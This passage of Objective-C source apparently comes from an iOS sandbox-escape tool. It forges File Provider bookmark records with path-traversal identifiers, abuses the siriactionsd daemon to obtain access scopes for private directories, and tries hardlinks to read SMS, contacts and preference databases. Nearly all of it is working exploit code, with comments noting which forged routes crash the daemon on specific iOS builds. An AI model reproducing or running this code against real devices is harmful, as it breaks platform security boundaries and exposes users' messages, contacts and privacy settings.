    return [NSString stringWithFormat:@"%@ | retry %@ | local %@", r, r2, r3];
}

static NSString *ProbeDirectResolve(void) { return ProbeWithRetry(0); }
static NSString *ProbePrivilegedConnect(void) { return ProbeWithRetry(0x1000); }

#pragma mark - process + signature introspection

/// libproc is private; resolve it at runtime. proc_listallpids returning >0 tells us
/// whether the daemon is actually alive, which NSXPC's "interrupted" cannot.
typedef int (*HDProcListAllPidsFn)(void *, int);
typedef int (*HDProcNameFn)(int, void *, uint32_t);

/// Raw result of the last proc_listallpids call so diagnostics can distinguish
/// "symbol missing" (INT_MIN) from "sandbox returned 0" (0) from an error (-1).
static int gProcRaw = INT_MIN;
static int gProcErrno = 0;

static NSArray<NSString *> *RunningDaemonNames(void) {
    static HDProcListAllPidsFn listFn;
    static HDProcNameFn nameFn;
    static dispatch_once_t once;
    dispatch_once(&once, ^{
        listFn = (HDProcListAllPidsFn)dlsym(RTLD_DEFAULT, "proc_listallpids");
        nameFn = (HDProcNameFn)dlsym(RTLD_DEFAULT, "proc_name");
    });
    if (!listFn || !nameFn) { gProcRaw = INT_MIN; return nil; }
    int cap = 4096;
    pid_t *pids = malloc(sizeof(pid_t) * (size_t)cap);
    if (!pids) return nil;
    int n = listFn(pids, cap * (int)sizeof(pid_t));
    gProcRaw = n;
    gProcErrno = errno;
    NSMutableArray *hits = [NSMutableArray array];
    for (int i = 0; i < n && i < cap; i++) {
        char name[64] = {0};
        if (nameFn(pids[i], name, sizeof(name)) <= 0) continue;
        NSString *s = [NSString stringWithUTF8String:name];
        if (s) [hits addObject:s];
    }
    free(pids);
    return hits;
}

/// proc_listallpids is denied to the app sandbox (raw=0/errno=1 on 27.x), but
/// proc_name(pid) is still answered for same-user processes on many builds. Scan a
/// pid range so the diagnostics can say whether siriactionsd is actually running
/// instead of "proc enumeration unavailable".
static NSString *ScanDaemonPids(void) {
    static HDProcNameFn nameFn;
    static dispatch_once_t once;
    dispatch_once(&once, ^{ nameFn = (HDProcNameFn)dlsym(RTLD_DEFAULT, "proc_name"); });
    if (!nameFn) return @"proc_name unavailable";
    int named = 0;
    NSMutableArray<NSString *> *hits = [NSMutableArray array];
    for (pid_t p = 1; p < 4096; p++) {
        char buf[64] = {0};
        if (nameFn(p, buf, sizeof(buf)) <= 0) continue;
        named++;
        NSString *s = [NSString stringWithUTF8String:buf];
        if (s && ([s containsString:@"siri"] || [s containsString:@"hortcut"] ||
                  [s containsString:@"Shortcuts"]))
            [hits addObject:[NSString stringWithFormat:@"%d:%@", p, s]];
    }
    return [NSString stringWithFormat:@"named=%d hits=%@", named,
            hits.count ? [hits componentsJoinedByString:@","] : @"none"];
}

/// Entitlements of our own process. If application-identifier is missing, the app was
/// installed with an ad-hoc signature and the daemon's audit-token check will reject it.
typedef void *(*HDSecTaskCreateSelfFn)(CFAllocatorRef);
typedef CFTypeRef (*HDSecTaskCopyEntFn)(void *, CFStringRef, CFErrorRef *);

static NSString *SelfEntitlement(NSString *key) {
    static HDSecTaskCreateSelfFn createFn;
    static HDSecTaskCopyEntFn copyFn;
    static dispatch_once_t once;
    dispatch_once(&once, ^{
        createFn = (HDSecTaskCreateSelfFn)dlsym(RTLD_DEFAULT, "SecTaskCreateFromSelf");
        copyFn = (HDSecTaskCopyEntFn)dlsym(RTLD_DEFAULT, "SecTaskCopyValueForEntitlement");
    });
    if (!createFn || !copyFn) return @"SecTask unavailable";
    void *task = createFn(NULL);
    if (!task) return @"no SecTask";
    CFTypeRef v = copyFn(task, (__bridge CFStringRef)key, NULL);
    NSString *out = v ? [NSString stringWithFormat:@"%@", (__bridge id)v] : @"(absent)";
    if (v) CFRelease(v);
    CFRelease(task);
    return out;
}

/// Pull printable strings out of the daemon binary that look like client entitlement
/// names, so a connection rejected on entitlement grounds can say which one.
static NSArray<NSString *> *DaemonEntitlementStrings(NSString *path) {
    NSData *d = [NSData dataWithContentsOfFile:path options:NSDataReadingMappedIfSafe error:NULL];
    if (!d.length) return nil;
    const uint8_t *b = d.bytes;
    NSUInteger n = d.length;
    NSMutableSet *set = [NSMutableSet set];
    NSUInteger start = 0;
    BOOL inRun = NO;
    for (NSUInteger i = 0; i <= n; i++) {
        BOOL printable = i < n && b[i] >= 32 && b[i] < 127;
        if (printable) {
            if (!inRun) { start = i; inRun = YES; }
            continue;
        }
        if (inRun) {
            NSUInteger len = i - start;
            if (len >= 8 && len <= 180) {
                NSString *s = [[NSString alloc] initWithBytes:b + start length:len
                                                     encoding:NSASCIIStringEncoding];
                BOOL interesting = [s containsString:@"allowFileBookmarks"] ||
                                   [s containsString:@"BookmarksAccess"] ||
                                   [s containsString:@"entitlement"] ||
                                   ([s hasPrefix:@"com.apple"] &&
                                    ([s containsString:@"shortcut"] || [s containsString:@"siri"] ||
                                     [s containsString:@"private"]));
                if (s && interesting) [set addObject:s];
            }
            inRun = NO;
            if (set.count > 60) break;
        }
    }
    return set.count ? [[set allObjects] sortedArrayUsingSelector:@selector(compare:)] : @[];
}

/// Send one forged 0x2070 and report the reply. If the channel dies on the rebuilt
/// bookmark, retry the same fp id as a minimal TOC patch on a fresh connection: that
/// distinguishes "iOS 15 cannot parse our re-serialized layout" from "iOS 15 rejects
/// the forged provider/item". A following daemon probe separates a crash-and-respawn
/// from a plain refusal.
static NSString *ForgeProbeLine(NSData *carrierBM, NSString *fpid, uint32_t recType) {
    if (!gConn || gConnDead) hd_connect();
    if (!gConn) return @"no connection";
    NSData *payload = [fpid dataUsingEncoding:NSUTF8StringEncoding];
    NSString *rebuildErr = nil;
    NSData *forged = RebuildWithKey(carrierBM, 0x2070, payload, recType, NO, &rebuildErr);
    if (!forged)
        return [NSString stringWithFormat:@"rebuild failed: %@", rebuildErr ?: @"?"];
    NSString *u = nil, *err = nil;
    NSData *sc = nil;
    if (HDResolveBookmark(forged, &u, &sc, 6.0, &err))
        return [NSString stringWithFormat:@"rebuild ok, token %luB, url %@",
                (unsigned long)sc.length, u ?: @"?"];
    usleep(250 * 1000);        // let a peer-side invalidation land
    BOOL dead = gConnDead;
    NSString *line = [NSString stringWithFormat:@"rebuild %@%@", err ?: @"refused",
                      dead ? @" [channel dead]" : @""];
    if (!dead)
        return [line stringByAppendingFormat:@" | daemon: %@", ProbeDirectResolve()];

    NSData *patched = PatchKey(carrierBM, 0x2070, payload, recType, &rebuildErr);
    if (!patched)
        return [line stringByAppendingFormat:@" | patch failed: %@", rebuildErr ?: @"?"];
    NSDictionary *c = hd_connect();
    if (!gConn)
        return [line stringByAppendingFormat:@" | reconnect: %@", c[@"error"] ?: @"failed"];
    u = nil; err = nil; sc = nil;
    if (HDResolveBookmark(patched, &u, &sc, 6.0, &err))
        return [line stringByAppendingFormat:@" | patch ok, token %luB, url %@",
                (unsigned long)sc.length, u ?: @"?"];
    return [line stringByAppendingFormat:@" | patch %@%@ | daemon: %@",
            err ?: @"refused", gConnDead ? @" [channel dead]" : @"", ProbeDirectResolve()];
}

/// One-shot `fid=` probe. A rejected id invalidates the daemon exactly like the rebuild
/// does, so the TOC-patch retry cannot succeed; skipping it halves the crash count of a
/// sweep and keeps the follow-up connections quick.
static NSString *FidProbeLine(NSData *carrierBM, NSString *fpid, uint32_t recType) {
    if (!gConn || gConnDead) hd_connect();
    if (!gConn) return @"no connection";
    NSString *er = nil;
    NSData *forged = RebuildWithKey(carrierBM, 0x2070,
                                    [fpid dataUsingEncoding:NSUTF8StringEncoding],
                                    recType, NO, &er);
    if (!forged) return [NSString stringWithFormat:@"rebuild failed: %@", er ?: @"?"];
    NSString *u = nil, *err = nil;
    NSData *sc = nil;
    if (HDResolveBookmark(forged, &u, &sc, 4.0, &err))
        return [NSString stringWithFormat:@"ok, token %luB, url %@",
                (unsigned long)sc.length, u ?: @"?"];
    usleep(250 * 1000);        // let a peer-side invalidation land
    return [NSString stringWithFormat:@"%@%@", err ?: @"refused",
            gConnDead ? @" [channel dead]" : @""];
}

/// One-shot report of every precondition the grant routes depend on. The UI shows
/// these lines verbatim so a failure on a new iOS build says which step broke
/// instead of the generic "grant failed".
NSDictionary *hd_diag(void) {
    NSMutableArray<NSString *> *lines = [NSMutableArray array];
    NSDictionary *idn = hd_identity();
    [lines addObject:[NSString stringWithFormat:@"device %@ — iOS %@ (%@)",
                      idn[@"machine"], idn[@"os"], idn[@"build"]]];
    [lines addObject:[NSString stringWithFormat:@"bundle %@ — uid %@ pid %@",
                      idn[@"bundleID"], idn[@"uid"], idn[@"pid"]]];

    NSDictionary *c = hd_connect();
    [lines addObject:[NSString stringWithFormat:@"connect ok=%@ protocol=%@ control=%@ error=%@",
                      c[@"ok"], c[@"protocolReal"], c[@"control"] ?: @"-", c[@"error"] ?: @"-"]];
    [lines addObject:[NSString stringWithFormat:@"dlopen: %@", gLoadSummary ?: @"not attempted"]];
    [lines addObject:[NSString stringWithFormat:@"protocol: %@", ProtocolSummary()]];
    [lines addObject:[NSString stringWithFormat:@"direct resolve (no control): %@", ProbeDirectResolve()]];

    NSArray<NSString *> *events = nil;
    @synchronized (ConnEventsLock()) { events = gConnEvents ? [gConnEvents copy] : nil; }
    [lines addObject:[NSString stringWithFormat:@"connection events: %@",
                      events.count ? [events componentsJoinedByString:@" | "] : @"none"]];

    // Does launchd even know the name, and can this sandbox look it up?
    NSArray<NSString *> *services = @[
        @"com.apple.siri.VoiceShortcuts.xpc",
        @"com.apple.siri.voice-shortcuts.xpc",
        @"com.apple.shortcuts.VoiceShortcuts.xpc",
        @"com.apple.siriactionsd",
        @"com.apple.shortcutsd",
    ];
    for (NSString *svc in services) {
        mach_port_t port = MACH_PORT_NULL;
        kern_return_t kr = bootstrap_look_up2(bootstrap_port, svc.UTF8String, &port, 0, 0, 0);
        if (kr == KERN_SUCCESS && port != MACH_PORT_NULL)
            mach_port_deallocate(mach_task_self(), port);
        [lines addObject:[NSString stringWithFormat:@"mach lookup %@ — kr=%d%@",
                          svc, kr, kr == KERN_SUCCESS ? @" (visible)" : @" (denied/unknown)"]];
    }

    [lines addObject:[NSString stringWithFormat:@"raw xpc %@ — %@",
                      @"com.apple.siri.VoiceShortcuts.xpc",
                      XPCProbe(@"com.apple.siri.VoiceShortcuts.xpc", YES)]];
    [lines addObject:[NSString stringWithFormat:@"raw xpc %@ — %@",
                      @"com.apple.siriactionsd.xpc",
                      XPCProbe(@"com.apple.siriactionsd.xpc", YES)]];
    [lines addObject:[NSString stringWithFormat:@"raw xpc %@ (control) — %@",
                      @"com.apple.cfprefsd.xpc.daemon",
                      XPCProbe(@"com.apple.cfprefsd.xpc.daemon", YES)]];
    // If a raw ping woke the daemon, a fresh NSXPC connection should now answer.
    NSDictionary *c2 = hd_connect();
    [lines addObject:[NSString stringWithFormat:@"reconnect after probes: ok=%@ control=%@ error=%@",
                      c2[@"ok"], c2[@"control"] ?: @"-", c2[@"error"] ?: @"-"]];
    [lines addObject:[NSString stringWithFormat:@"privileged connect: %@", ProbePrivilegedConnect()]];

    // Names exactly as the daemon's launchd jobs declare them.
    NSArray<NSString *> *plists = @[
        @"/System/Library/LaunchDaemons/com.apple.siriactionsd.plist",
        @"/System/Library/LaunchDaemons/com.apple.shortcutsd.plist",
    ];
    NSString *daemonPath = nil;
    for (NSString *pl in plists) {
        NSDictionary *d = [NSDictionary dictionaryWithContentsOfFile:pl];
        if (!d) { [lines addObject:[NSString stringWithFormat:@"plist %@ — unreadable", pl]]; continue; }
        NSArray *mach = [(d[@"MachServices"] ?: @{}) allKeys];
        [lines addObject:[NSString stringWithFormat:@"plist %@ — program=%@ MachServices=%@",
                          [pl lastPathComponent], d[@"Program"] ?: d[@"BundleProgram"] ?: @"-",
                          mach.count ? [mach componentsJoinedByString:@","] : @"none"]];
        NSArray *args = d[@"ProgramArguments"];
        [lines addObject:[NSString stringWithFormat:@"plist %@ — args=%@ RequireEntitlement=%@ UserName=%@",
                          [pl lastPathComponent],
                          args.count ? [args componentsJoinedByString:@" "] : @"-",
                          d[@"RequireEntitlement"] ?: @"-", d[@"UserName"] ?: @"-"]];
        // Every scalar key matters here: KeepAlive/RunAtLoad/LaunchOnlyOnce/
        // EnablePressuredExit/ThrottleInterval decide whether launchd will spawn the
        // daemon for a client at all, and MachServices entries can carry ResetAtClose.
        NSMutableArray<NSString *> *kv = [NSMutableArray array];
        for (NSString *k in [d.allKeys sortedArrayUsingSelector:@selector(compare:)]) {
            id v = d[k];
            if ([k isEqualToString:@"MachServices"] && [v isKindOfClass:[NSDictionary class]]) {
                for (NSString *svc in [v allKeys]) {
                    id opts = v[svc];
                    if ([opts isKindOfClass:[NSDictionary class]] && [opts count])
                        [kv addObject:[NSString stringWithFormat:@"%@=%@", svc, opts]];
                    else
                        [kv addObject:svc];
                }
            } else if ([v isKindOfClass:[NSString class]] || [v isKindOfClass:[NSNumber class]]) {
                [kv addObject:[NSString stringWithFormat:@"%@=%@", k, v]];
            }
        }
        [lines addObject:[NSString stringWithFormat:@"plist keys %@ — %@",
                          [pl lastPathComponent], [kv componentsJoinedByString:@" "]]];
        if (!daemonPath) daemonPath = args.count ? args[0] : (d[@"Program"] ?: nil);
    }
    if (!daemonPath) daemonPath = @"/usr/libexec/siriactionsd";
    NSArray<NSString *> *entStrings = DaemonEntitlementStrings(daemonPath);
    if (!entStrings) {
        [lines addObject:[NSString stringWithFormat:@"daemon binary %@ — unreadable", daemonPath]];
    } else {
        NSUInteger show = MIN(entStrings.count, (NSUInteger)14);
        [lines addObject:[NSString stringWithFormat:@"daemon strings (%lu): %@",
                          (unsigned long)entStrings.count,
                          [[entStrings subarrayWithRange:NSMakeRange(0, show)]
                           componentsJoinedByString:@", "]]];
    }

    // Is the daemon running at all? sysctl is sandboxed on modern iOS; libproc usually
    // still answers and is the check that matters.
    NSArray<NSString *> *allProcs = RunningDaemonNames();
    if (allProcs) {
        NSMutableArray *hits = [NSMutableArray array];
        for (NSString *name in allProcs) {
            if ([name containsString:@"siri"] || [name containsString:@"hortcut"] ||
                [name isEqualToString:@"SpringBoard"])
                if (![hits containsObject:name]) [hits addObject:name];
        }
        [lines addObject:[NSString stringWithFormat:@"processes (%lu visible, raw=%d errno=%d): %@",
                          (unsigned long)allProcs.count, gProcRaw, gProcErrno,
                          hits.count ? [hits componentsJoinedByString:@","] : @"no siri/shortcut daemon"]];
    } else {
        [lines addObject:[NSString stringWithFormat:@"processes: libproc unavailable (raw=%d errno=%d)",
                          gProcRaw, gProcErrno]];
    }
    [lines addObject:[NSString stringWithFormat:@"pid scan: %@", ScanDaemonPids()]];

    // Signature of this app, as the daemon's audit token sees it.
    for (NSString *key in @[@"application-identifier", @"com.apple.developer.team-identifier",
                            @"get-task-allow", @"platform-application",
                            @"com.apple.developer.siri",
                            @"com.apple.private.security.no-sandbox"]) {
        [lines addObject:[NSString stringWithFormat:@"entitlement %@ = %@", key, SelfEntitlement(key)]];
    }
    // Testing on this device: a free Apple ID development profile reaches
    // siriactionsd, while an ad-hoc/shared-certificate install gets 4097. The
    // distinguishing fact is the presence of a real application-identifier, not
    // com.apple.developer.siri (which a free profile does not carry either).
    if ([SelfEntitlement(@"application-identifier") isEqualToString:@"(absent)"])
        [lines addObject:@"signature is AD-HOC (no application-identifier) — siriactionsd "
                          @"will reject it with 4097; install with a development profile "
                          @"(free Apple ID is enough)"];

    // Our own Documents is readable without a grant, so its bookmark is the only blob
    // source that works on a device with no iCloud Drive. Show exactly what it holds.
    NSString *ownBMErr = nil;
    NSData *ownBM = BookmarkFor([NSHomeDirectory() stringByAppendingPathComponent:@"Documents"],
                                &ownBMErr);
    if (ownBM.length) {
        NSMutableArray<NSString *> *keys = [NSMutableArray array];
        for (NSNumber *k in BMKeys(ownBM))
            [keys addObject:[NSString stringWithFormat:@"0x%x", k.unsignedIntValue]];
        NSData *rec = BMRecordFor(ownBM, 0x2070, NULL);
        NSString *fpid = rec.length
            ? [[NSString alloc] initWithData:rec encoding:NSUTF8StringEncoding] : nil;
        [lines addObject:[NSString stringWithFormat:
            @"own docs bookmark — %lu B, keys %@, 0x2070=%@",
            (unsigned long)ownBM.length,
            keys.count ? [keys componentsJoinedByString:@","] : @"-",
            fpid.length ? fpid : @"none"]];
    } else {
        [lines addObject:[NSString stringWithFormat:@"own docs bookmark — failed: %@",
                          ownBMErr ?: @"nil"]];
    }

    NSString *carrierErr = nil;
    NSData *bm = nil;
    NSString *blob = nil, *dom = nil;
    BOOL carrierOK = FPCarrier(&bm, &blob, &dom, &carrierErr);
    if (carrierOK) {
        [lines addObject:[NSString stringWithFormat:@"carrier ok — blob %lu B, domain %@",
                          (unsigned long)blob.length, dom ?: @"-"]];
    } else {
        [lines addObject:[NSString stringWithFormat:@"carrier FAILED — %@", carrierErr ?: @"?"]];
    }

    // Forge isolation. iOS 15.8.4 invalidates the connection on the forged resolve, so
    // run the same rebuild with four different payloads: identity (proves the rebuild
    // itself), the LocalStorage inode, a provider-only swap, and the Photos traversal.
    if (carrierOK) {
        uint32_t recType = 0;
        NSData *rec = BMRecordFor(bm, 0x2070, &recType);
        NSString *origFPID = rec.length
            ? [[NSString alloc] initWithData:rec encoding:NSUTF8StringEncoding] : nil;
        [lines addObject:[NSString stringWithFormat:@"carrier fpid (type 0x%x) — %@",
                          recType, origFPID ?: @"nil"]];

        NSString *cprov = nil, *cdom = nil, *citem = nil;
        NSRange comRange = origFPID.length
            ? [origFPID rangeOfString:@"/com." options:0
                               range:NSMakeRange(4, origFPID.length - 4)]
            : NSMakeRange(NSNotFound, 0);
        if (comRange.location != NSNotFound) {
            NSArray<NSString *> *rp = [[origFPID substringFromIndex:comRange.location + 1]
                                       componentsSeparatedByString:@"/"];
            if (rp.count >= 3) {
                cprov = rp[0];
                cdom = rp[1];
                citem = [[rp subarrayWithRange:NSMakeRange(2, rp.count - 2)]
                         componentsJoinedByString:@"/"];
            }
        }

        if (origFPID.length)
            [lines addObject:[NSString stringWithFormat:@"forge identity — %@",
                              ForgeProbeLine(bm, origFPID, recType)]];

        // `fid=` names items by st_ino in the LocalStorage provider's namespace. Our own
        // Documents proves the route still works with the current carrier; Library's 47
        // was answered with 4101 in the last build, because Library is not an item any
        // provider owns. Keep the Documents line as a canary.
        NSString *docs = [NSHomeDirectory() stringByAppendingPathComponent:@"Documents"];
        struct stat dst = {0};
        if (lstat(docs.fileSystemRepresentation, &dst) == 0 && dst.st_ino > 0)
            [lines addObject:[NSString stringWithFormat:
                @"forge LocalStorage fid=%llu (docs st_ino) — %@",
                (unsigned long long)dst.st_ino,
                FidProbeLine(bm, FPIDMake(blob, @"com.apple.FileProvider.LocalStorage",
                                          @"", [NSString stringWithFormat:@"fid=%llu",
                                               (unsigned long long)dst.st_ino]), recType)]];

        if (cprov.length && citem.length)
            [lines addObject:[NSString stringWithFormat:@"forge provider-only — %@",
                              ForgeProbeLine(bm, FPIDMake(blob, @"com.apple.mobileslideshow.PhotosFileProvider",
                                                           cdom ?: @"", citem), recType)]];
        [lines addObject:[NSString stringWithFormat:@"forge photos Media — %@",
                          ForgeProbeLine(bm, FPIDMake(blob, @"com.apple.mobileslideshow.PhotosFileProvider",
                                                       @"", @"../../../../../Media"), recType)]];
        // CloudDocs is the carrier now, so its provider can be asked for forged items
        // too. Its root resolves to com~apple~CloudDocs; if relative items are accepted,
        // climbing out names Mobile Documents and then Library itself.
        for (NSString *item in @[@"..", @"../..", @"../../.."]) {
            [lines addObject:[NSString stringWithFormat:@"forge CloudDocs %@ — %@", item,
                              FidProbeLine(bm, FPIDMake(blob,
                                  @"com.apple.CloudDocs.MobileDocumentsFileProvider", @"", item),
                                             recType)]];
        }
        // PhotosFS allowed Containers wholesale, so ask whether it also owns specific
        // Library subdirectories even though the Library root kills it.
        for (NSString *sub in @[@"Library/Caches", @"Library/Preferences", @"Library/Keyboard"]) {
            [lines addObject:[NSString stringWithFormat:@"forge photos %@ — %@", sub,
                              FidProbeLine(bm, FPIDMake(blob,
                                  @"com.apple.mobileslideshow.PhotosFileProvider", @"",
                                  [@"../../../../../" stringByAppendingString:sub]), recType)]];
        }
        // Home and Library-via-Media were answered on 15.8.4: both kill the provider, so
        // they are not repeated here.
    }

    NSDictionary *grant = hd_grant(@"/private/var/mobile/Library/Mobile Documents");
    [lines addObject:[NSString stringWithFormat:@"grant Mobile Documents ok=%@ route=%@ stage=%@ error=%@",
                      grant[@"ok"], grant[@"route"] ?: @"-", grant[@"stage"] ?: @"-",
                      grant[@"error"] ?: @"-"]];

    // The daemon's plain bookmark route minted a scope for Library/Mobile Documents
    // (that is why the grant above says "already"), so its sandbox is not blind to
    // Library. Ask for the other Library subdirectories the same way. Plain only: the
    // Photos/fid attempts kill the daemon, and each success here is a new readable
    // subtree without any forgery at all.
    for (NSString *sub in @[@"Library", @"Library/Caches", @"Library/Preferences",
                            @"Library/Logs", @"Library/Keyboard", @"Library/SMS",
                            @"Library/AddressBook", @"Library/CallHistoryDB",
                            @"Library/Accounts", @"Library/CoreDuet", @"Library/TCC",
                            @"Library/Agent", @"Library/Assistant",
                            @"Library/UserNotifications", @"Library/Biome",
                            @"Library/FrontBoard"]) {
        NSString *p = [@"/private/var/mobile/" stringByAppendingString:sub];
        NSData *pbm = BookmarkFor(p, NULL);
        if (!pbm.length) {
            [lines addObject:[NSString stringWithFormat:@"plain %@ — no bookmark", sub]];
            continue;
        }
        NSString *u = nil, *err = nil;
        NSData *scope = nil;
        if (!HDResolveBookmark(pbm, &u, &scope, 3.0, &err)) {
            [lines addObject:[NSString stringWithFormat:@"plain %@ — %@", sub, err ?: @"refused"]];
            continue;
        }
        if (scope.length) ConsumeScope(scope);
        NSDictionary *st = hd_status(p);
        [lines addObject:[NSString stringWithFormat:
            @"plain %@ — ok token %luB url %@ | readable=%@ writable=%@ listable=%@",
            sub, (unsigned long)scope.length, u ?: @"?",
            st[@"readable"], st[@"writable"], st[@"listable"]]];
    }

    NSArray<NSString *> *roots = @[
        @"/private/var/mobile/Media",
        @"/private/var/mobile/Containers",
        @"/private/var/mobile/Containers/Data/Application",
        @"/private/var/mobile/Library",
        @"/private/var/mobile/Library/Mobile Documents",
        @"/private/var/mobile/Library/Mobile Documents/com~apple~CloudDocs",
        @"/private/var/mobile",
    ];
    for (NSString *root in roots) {
        NSDictionary *st = hd_status(root);
        [lines addObject:[NSString stringWithFormat:@"stat %@ — exists=%@ readable=%@ writable=%@ errno=%@",
                          root, st[@"exists"], st[@"readable"], st[@"writable"], st[@"errnoValue"]]];
    }

    // Exercise the real ladder on the roots the browser exposes, so the report shows
    // which route wins and what the stat looks like after its token is consumed.
    for (NSString *root in @[@"/private/var/mobile/Media",
                             @"/private/var/mobile/Containers",
                             @"/private/var/mobile/Library",
                             @"/private/var/mobile/Containers/Data/Application",
                             @"/private/var/containers",
                             @"/private/var/containers/Bundle/Application"]) {
        NSDictionary *g = hd_grant(root);
        NSDictionary *st = hd_status(root);
        [lines addObject:[NSString stringWithFormat:
            @"grant %@ ok=%@ route=%@ token=%@/%@B stage=%@ | readable=%@ writable=%@ listable=%@ | %@",
            root, g[@"ok"], g[@"route"] ?: @"-", g[@"tokenClass"] ?: @"-",
            g[@"tokenBytes"] ?: @0, g[@"stage"] ?: @"-",
            st[@"readable"], st[@"writable"], st[@"listable"], g[@"error"] ?: @"-"]];
    }
    // Hardlink probe. Media is read-write through the consumed Photos token, and a
    // hardlink created inside Media names the same inode through an allowed path. If
    // link(2) is permitted from a Library source, this reads Library files without any
    // daemon token at all; the Documents link tells us whether the block is the token
    // or the app sandbox itself.
    {
        NSArray<NSString *> *cands = @[
            @"/private/var/mobile/Library/Preferences/.GlobalPreferences.plist",
            @"/private/var/mobile/Library/Preferences/com.apple.springboard.plist",
            @"/private/var/mobile/Library/SMS/sms.db",
            @"/private/var/mobile/Library/AddressBook/AddressBook.sqlitedb",
        ];
        NSString *media = @"/private/var/mobile/Media";
        NSUInteger i = 0;
        for (NSString *src in cands) {
            NSString *dst = [media stringByAppendingPathComponent:
                             [NSString stringWithFormat:@"hdlink%lu", (unsigned long)i++]];
            unlink(dst.fileSystemRepresentation);
            errno = 0;
            int r = link(src.fileSystemRepresentation, dst.fileSystemRepresentation);
            int e = errno;
            if (r == 0) {
                NSData *d = [NSData dataWithContentsOfFile:dst options:0 error:NULL];
                [lines addObject:[NSString stringWithFormat:
                    @"hardlink %@ → Media ok, read %lu B", src, (unsigned long)d.length]];
                unlink(dst.fileSystemRepresentation);
            } else {
                [lines addObject:[NSString stringWithFormat:
                    @"hardlink %@ failed errno=%d (%s)", src, e, strerror(e)]];
            }
        }
        NSString *docDst = [NSHomeDirectory() stringByAppendingPathComponent:@"Documents/hdlink"];
        unlink(docDst.fileSystemRepresentation);
        errno = 0;
        int r = link(cands.firstObject.fileSystemRepresentation, docDst.fileSystemRepresentation);
        int e = errno;
        [lines addObject:[NSString stringWithFormat:@"hardlink .GlobalPreferences → Documents %@ (errno=%d)",
                          r == 0 ? @"ok" : @"failed", e]];
        if (r == 0) {
            NSData *d = [NSData dataWithContentsOfFile:docDst options:0 error:NULL];
            [lines addObject:[NSString stringWithFormat:@"hardlink Documents read %lu B",
                              (unsigned long)d.length]];
            unlink(docDst.fileSystemRepresentation);
        }
    }
    // Closing check: whatever the routes above achieved, is Library inside it yet?
    {
        NSDictionary *st = hd_status(@"/private/var/mobile/Library");
        [lines addObject:[NSString stringWithFormat:
            @"Library after grants — readable=%@ writable=%@ listable=%@",
            st[@"readable"], st[@"writable"], st[@"listable"]]];
    }
    for (NSString *line in lines) L(@"diag: %@", line);
    return @{ @"ok": @YES, @"lines": lines, @"carrierOK": @(carrierOK) };
}


